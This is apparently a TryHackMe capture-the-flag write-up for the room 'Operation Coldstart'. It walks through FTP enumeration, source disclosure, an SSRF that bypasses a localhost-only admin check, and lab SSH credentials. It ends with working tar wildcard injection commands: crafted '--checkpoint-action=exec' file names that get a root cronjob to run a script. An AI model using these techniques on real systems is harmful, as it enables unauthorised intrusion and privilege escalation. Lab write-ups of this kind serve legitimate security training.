# TryHackMe – Operation Coldstart Write-up

## Room Overview

Operation Coldstart is a web exploitation and Linux privilege escalation focused room involving:

- FTP Enumeration
- Source Code Disclosure
- SSRF (Server-Side Request Forgery)
- Localhost Admin Bypass
- Credential Disclosure
- SSH Access
- Tar Wildcard Injection Privilege Escalation

---

# 1. Enumeration

I started with an Nmap scan against the target.

```bash
nmap TARGET_IP
```
### image
Open ports discovered:

21/tcp  open  ftp
22/tcp  open  ssh
80/tcp  open  http

The web application hosted a URL Preview Service.

While performing directory enumeration using Gobuster:
```bash
gobuster dir -u http://TARGET_IP -w /usr/share/wordlists/dirb/common.txt
```
Interesting directories discovered:
```text
/admin
/preview
```
However, direct access returned: `403 Forbidden` This suggested the endpoint was restricted internally.

# 2. FTP Enumeration
Anonymous FTP login was enabled on the server.
```bash
ftp TARGET_IP
```
Credentials used:
```text
anonymous
anonymous
```
Inside the FTP server, I found:
```bash
backup.tar.gz
```
The archive was downloaded and extracted 
# 3. Source Code Disclosure

The extracted backup contained:
```text
app.py
README.md
venv/
```
Inspecting app.py revealed important application logic.

The application only allowed requests to:
```Python
ALLOWED_HOSTS = {"kestrel.thm"}
```
Additionally, the /admin route contained:
```Python
if not request.remote_addr.startswith("127."):
    abort(403)
```
This indicated:

only localhost could access /admin
the preview feature performed server-side requests
SSRF was likely possible

#4. SSRF Exploitation

Using the preview feature, I supplied the following URL:
```text
http://kestrel.thm/admin/
```
The request succeeded because the application itself made the request internally from 127.0.0.1.

Further enumeration revealed another endpoint:
```text
http://kestrel.thm/admin/notes
```
This exposed internal SSH credentials.

#5. SSH Access

Discovered credentials:
```text
user: webdev
pass: V0ltLabs#summer
```
SSH access was obtained using:
```bash
ssh webdev@TARGET_IP
```
After login, the user flag was retrieved

#6. Privilege Escalation Enumeration

During local enumeration, an interesting writable directory was discovered:
```text
/opt/backups
```
Searching for backup-related files revealed:
```text
/etc/cron.d/voltlabs-backup
```
Searching into them and by carefully looking u can find something fishy ...

#7. Tar Wildcard Injection Exploit

This cronjob was vulnerable to tar wildcard injection.

A malicious script was created:
```bash
echo 'cp /root/flag.txt /tmp/flag.txt && chmod 777 /tmp/flag.txt' > shell.sh
chmod +x shell.sh
```
Malicious tar option filenames were then created:
```bash
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```
When the cronjob executed:
```bash
tar czf /var/backups/uploads.tgz *
```
Tar interpreted the filenames as command-line options and executed the script as root.
After waiting for the cronjob to trigger, the final flag was retrieved from a folder .

# Vulnerabilities Identified
* Anonymous FTP Access
* Sensitive Source Code Disclosure
* SSRF (Server-Side Request Forgery)
* Localhost Access Restriction Bypass
* Credential Disclosure
* Weak Backup Automation Security
* Tar Wildcard Injection
* Privilege Escalation via Cronjob

# Conclusion

Operation Coldstart demonstrated a realistic attack chain beginning with simple enumeration and ending with full root compromise.

The room effectively combined:

* FTP Enumeration
* Source Code Analysis
* SSRF Exploitation
* Internal Admin Access
* SSH Access
* Linux Privilege Escalation

The most interesting part of the room was abusing the tar wildcard injection vulnerability through a root cronjob running inside a writable backup directory.

Overall, this was a very enjoyable and educational room for practicing both web exploitation and Linux privilege escalation techniques.
